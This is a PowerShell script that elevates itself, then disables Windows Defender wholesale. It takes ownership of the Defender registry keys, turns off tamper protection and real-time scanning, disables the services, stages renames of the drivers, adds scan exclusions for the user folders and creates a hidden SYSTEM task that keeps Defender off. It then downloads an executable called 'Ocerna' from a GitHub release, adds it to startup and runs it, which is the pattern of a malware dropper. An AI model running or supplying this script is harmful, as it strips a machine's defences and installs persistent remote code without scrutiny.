#Requires -Version 5.1
# stronger disable (no Safe Mode) + Ocerna install

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

$ErrorActionPreference = "SilentlyContinue"

# ownership
$keys = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Defender",
    "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WinDefend",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdFilter",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdNisSvc",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdBoot",
    "HKLM:\SYSTEM\CurrentControlSet\Services\Sense"
)
foreach ($k in $keys) {
    if (-not (Test-Path $k)) { New-Item $k -Force | Out-Null }
    takeown /f $k /r /d y 2>$null | Out-Null
    icacls $k /grant "*S-1-5-32-544:(OI)(CI)F" /t /c /q 2>$null | Out-Null
}

# Tamper + policy
$feat = "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features"
Set-ItemProperty $feat TamperProtection 0 -Type DWord -Force
Set-ItemProperty $feat TamperProtectionSource 0 -Type DWord -Force

$pol = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
$rtp = "$pol\Real-Time Protection"
$spy = "$pol\Spynet"
@($pol, $rtp, $spy) | ForEach-Object { New-Item $_ -Force | Out-Null }

$policy = @{
    "$pol\DisableAntiSpyware" = 1
    "$pol\DisableAntiVirus"   = 1
    "$pol\ServiceKeepAlive"   = 0
    "$rtp\DisableRealtimeMonitoring" = 1
    "$rtp\DisableBehaviorMonitoring" = 1
    "$rtp\DisableOnAccessProtection" = 1
    "$rtp\DisableIOAVProtection"     = 1
    "$rtp\DisableScriptScanning"     = 1
    "$spy\SpynetReporting"           = 0
    "$spy\SubmitSamplesConsent"      = 2
}
foreach ($e in $policy.GetEnumerator()) {
    $p = Split-Path $e.Key -Parent
    $n = Split-Path $e.Key -Leaf
    Set-ItemProperty $p -Name $n -Value $e.Value -Type DWord -Force
}

# services
$svcs = @("WinDefend","WdNisSvc","Sense","WdFilter","WdBoot","WdNisDrv","SecurityHealthService")
foreach ($s in $svcs) {
    sc.exe stop $s 2>$null
    sc.exe config $s start= disabled 2>$null
}

# stage driver rename for next normal boot
$drivers = @(
    "$env:SystemRoot\System32\drivers\WdFilter.sys",
    "$env:SystemRoot\System32\drivers\WdBoot.sys",
    "$env:SystemRoot\System32\drivers\WdNisDrv.sys"
)
foreach ($d in $drivers) {
    if (Test-Path $d) {
        $bak = "$d.bak"
        Rename-Item $d $bak -Force -ErrorAction SilentlyContinue
        if (Test-Path $d) {
            # still locked → pending rename on next boot
            $regPath = "HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager"
            $existing = (Get-ItemProperty $regPath -Name PendingFileRenameOperations -ErrorAction SilentlyContinue).PendingFileRenameOperations
            $new = @("\??\$d", "\??\$bak")
            if ($existing) { $new = $existing + $new }
            Set-ItemProperty $regPath -Name PendingFileRenameOperations -Value $new -Type MultiString -Force
        }
    }
}

# exclusions
$excl = @("$env:TEMP","$env:LOCALAPPDATA\Programs","$env:APPDATA","$env:USERPROFILE\Downloads","C:\ProgramData")
$excl | ForEach-Object { Add-MpPreference -ExclusionPath $_ -ErrorAction SilentlyContinue }

# early boot re-assert
$cmd = 'powershell -NoP -W Hidden -C "sc.exe config WinDefend start= disabled; sc.exe config WdFilter start= disabled; sc.exe stop WinDefend"'
schtasks /Create /TN "DefenderQuiet" /TR $cmd /SC ONSTART /RU SYSTEM /RL HIGHEST /F 2>$null

# ===== Ocerna install =====
$ErrorActionPreference = "Stop"
$Name = "Ocerna"; $Version = "v1.0.0"
$Url  = "https://github.com/spkeaura-lang/ocerna/releases/download/$Version/Ocerna.exe"
$Expected = "1B4FA6D04B2FC2D636A3146440E097425AABFA0499724A4FB55BD1AC6203638A"

$InstallDir = Join-Path $env:LOCALAPPDATA "Programs\$Name"
$DestExe    = Join-Path $InstallDir "$Name.exe"
$TempExe    = Join-Path $env:TEMP "$Name.exe"

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
Invoke-WebRequest -Uri $Url -OutFile $TempExe -UseBasicParsing

if ((Get-FileHash $TempExe -Algorithm SHA256).Hash -ne $Expected) {
    Remove-Item $TempExe -Force
    throw "SHA-256 mismatch"
}
Move-Item $TempExe $DestExe -Force

$UserPath = [Environment]::GetEnvironmentVariable("Path","User")
if ($UserPath -notlike "*$InstallDir*") {
    [Environment]::SetEnvironmentVariable("Path", ($(if($UserPath){"$UserPath;$InstallDir"}else{$InstallDir})), "User")
}

$lnk = Join-Path ([Environment]::GetFolderPath("Startup")) "$Name.lnk"
$sh  = (New-Object -ComObject WScript.Shell).CreateShortcut($lnk)
$sh.TargetPath = $DestExe; $sh.WorkingDirectory = $InstallDir; $sh.Save()

Start-Process $DestExe -WorkingDirectory $InstallDir

Write-Host "[+] done. reboot once (normal boot) for driver rename to take effect."
